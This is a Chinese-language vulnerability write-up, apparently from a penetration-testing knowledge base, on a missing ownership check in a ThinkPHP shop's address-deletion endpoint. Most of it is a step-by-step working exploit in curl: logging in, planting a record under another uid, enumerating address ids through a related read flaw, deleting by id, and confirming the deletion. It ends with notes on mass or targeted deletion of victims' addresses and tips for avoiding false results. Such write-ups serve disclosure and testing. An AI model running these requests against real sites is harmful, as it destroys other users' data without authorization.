# POST /mobile/address/deladdress 缺归属校验：任意会员仅凭 id 删除他人收货地址

## 0. 结论
删除接口只吃一个参数 `id`：

```http
POST /mobile/address/deladdress HTTP/1.1
Cookie: token=<HS256 JWT, sub=自身uid>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

id=5852
```
→ `200 / 34B  {"code":true,"msg":"删除成功"}`

而同一条记录（id=5852）的 `uid` 是 **999999999**，会话身份是 **uid=506**。
服务端既不比对记录 uid 与会话 uid，也不要求任何 uid/归属参数 ⇒ **写侧 / 破坏性 IDOR**。

## 1. 前置条件
- 任意可登录的**普通会员**账号（自建即可，不需要任何特殊权限）。
- 登录后 `Cookie: token=<HS256 JWT>`（`sub` = 自身 uid），可同时带 `PHPSESSID`。
- 目标地址的 `id`（自增整数；可由同模块读侧 IDOR `GET /mobile/address/editaddress/id/{n}` 枚举得到）。
- 直连源站：`curl -sk --noproxy '*'` 或 `requests(trust_env=False)`；走代理易 TLS 中断/响应改写 → 假阴性。
- 串行请求，间隔 ≥1.3s。

## 2. 复现（五步，含阴性对照）

### 2.1 登录取 token
```bash
H='https://<target>'
curl -sk --noproxy '*' -c cj.txt "$H/signin" | grep -oE 'name="__token__" value="[^"]+"'
curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/signin" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'mobile=<MEMBER_MOBILE>' \
  --data-urlencode 'password=<MEMBER_PASSWORD>' \
  --data-urlencode '__token__=<TOKEN>'
# → 200 {"code":200,"msg":"登陆成功",...}；Set-Cookie: token=<HS256 JWT, sub=自身uid>
T='<JWT>'
```

### 2.2 准备一条"非本人"记录（关键：不碰真实用户的地址）
若同站 `POST /mobile/address/addaddress` 采信客户端 `uid`
（见关联条目 `szcp5w-mobile-address-addaddress-client-uid-write-idor`），
就用它自建一条归属别人 uid 的记录 —— 这样既能证明越权，又零真实数据破坏：

```bash
curl -sk --noproxy '*' -X POST "$H/mobile/address/addaddress" -H "Cookie: token=$T" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'id=&name=ZZDEL999&mobile=13900009999&province_text=TSU&city_text=TSU-C&address=ZZADDR-DEL999&default=0&uid=999999999'
# → 200 {"code":true,"msg":"操作成功","url":"/mobile/address/index"}
```

查它的自增 id（该记录不进本人列表，按自增段 ±5 试探，500 = 空洞）：

```bash
for i in $(seq <N> <N+6>); do
  printf 'id=%-6s ' "$i"
  curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/$i" \
    | grep -oE "id=\"info\" value='[^']+'"; sleep 1.3
done
```

### 2.3 确认归属 ≠ 会话身份
```bash
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/5852" \
  | grep -oE "id=\"info\" value='[^']+'"
# → value='{"id":5852,"uid":999999999,"name":"ZZDEL999","mobile":"13900009999",...}'
#   操作者 uid=506 ≠ 记录 uid=999999999
```

### 2.4 核心：仅凭 id 删除
```bash
curl -sk --noproxy '*' -X POST "$H/mobile/address/deladdress" -H "Cookie: token=$T" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'id=5852'
# → 200 / 34B {"code":true,"msg":"删除成功"}
```
请求体里**没有 uid、没有 token 参数**，身份只由 Cookie 决定，而服务端没拿它做归属过滤。

### 2.5 读回证明"真删除"（不是假提示）
```bash
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/5852" -o /dev/null -w '%{http_code} %{size_download}\n'
# → 500  6651   （ThinkPHP 默认异常页：记录不存在）
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/index" | grep -c 5852
# → 0（列表中已无该 id）
```

### 2.6 阴性对照（不做这一步就无法排除"对任何 id 都返回成功"）
```bash
curl -sk --noproxy '*' -X POST "$H/mobile/address/deladdress" -H "Cookie: token=$T" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'id=99999999'
# → 200 / 35B {"code":false,"msg":"删除失败"}
```

## 3. 判据表
| 现象 | 结论 |
|---|---|
| 非属主 id 删除 → `{"code":true,"msg":"删除成功"}` 且 `editaddress` 读回 500 / index 中消失 | **归属校验缺失成立（写侧 IDOR）** |
| 不存在 id → `{"code":false,"msg":"删除失败"}` | 排除"任何 id 都成功"的假阳性 |
| 自身记录删除 → `code:true` 且读回 500 | 删除逻辑本身正常，缺的只是归属条件 |
| 返回 302 → `/signin` | 会话失效或该实例加了登录态校验（此时不成立） |
| 任何 id 都 `code:false` | 接口不可用或已被修复 |
| 删除成功但 `editaddress` 仍 200 且 info 不变 | 只是提示成功、实际未删（不成立） |

## 4. 影响
- 可对全站自增 address id 批量删除他人收货地址 —— **跨用户破坏性写**，不是只读泄露。
- 与同站读侧 IDOR（`editaddress` 可枚举任意 id 及归属人/手机号/住址）串联后，
  可**定向**删除指定受害者的地址簿，或大规模清空（电商/发货流程受扰）。
- 定 high：破坏性写入 + 全站可达，但需要地址 id，且不直接获取凭据。

## 5. 失败常见原因
1. **漏了 `X-Requested-With: XMLHttpRequest`** → 返回 HTML 或非预期分支。
2. 参数用 JSON 发 → ThinkPHP 只读 `$_POST`，取不到 `id`，恒 `code:false`。
3. 只看 HTTP 状态码 → 该站全程 200，判据必须看 body 的 `code`/`msg`/字节数。
4. 不做阴性对照 → 无法区分"删成功"与"接口对谁都回成功"。
5. 走代理 → 拿不到正确回执（第一假阴性来源）。
6. 直接拿真实用户 id 验证 → 破坏性动作；优先用 `addaddress` 的 uid 直控缺陷自建可控记录。

## 6. 关联条目
- 读侧 IDOR（枚举 id / 归属人 / 手机号 / 住址）：`szcp5w-mobile-address-editaddress-idor-pii`
- 写侧 uid 直控（造非本人记录，本条的前置工具）：`szcp5w-mobile-address-addaddress-client-uid-write-idor`
- 默认地址改道：`szcp5w-mobile-address-editdefault-cross-uid-default-flag-wri`

## 7. 检索词
IDOR、写侧越权、删除越权、归属校验缺失、收货地址、deladdress、address、ThinkPHP、会员系统、破坏性写、对象绑定校验、水平访问控制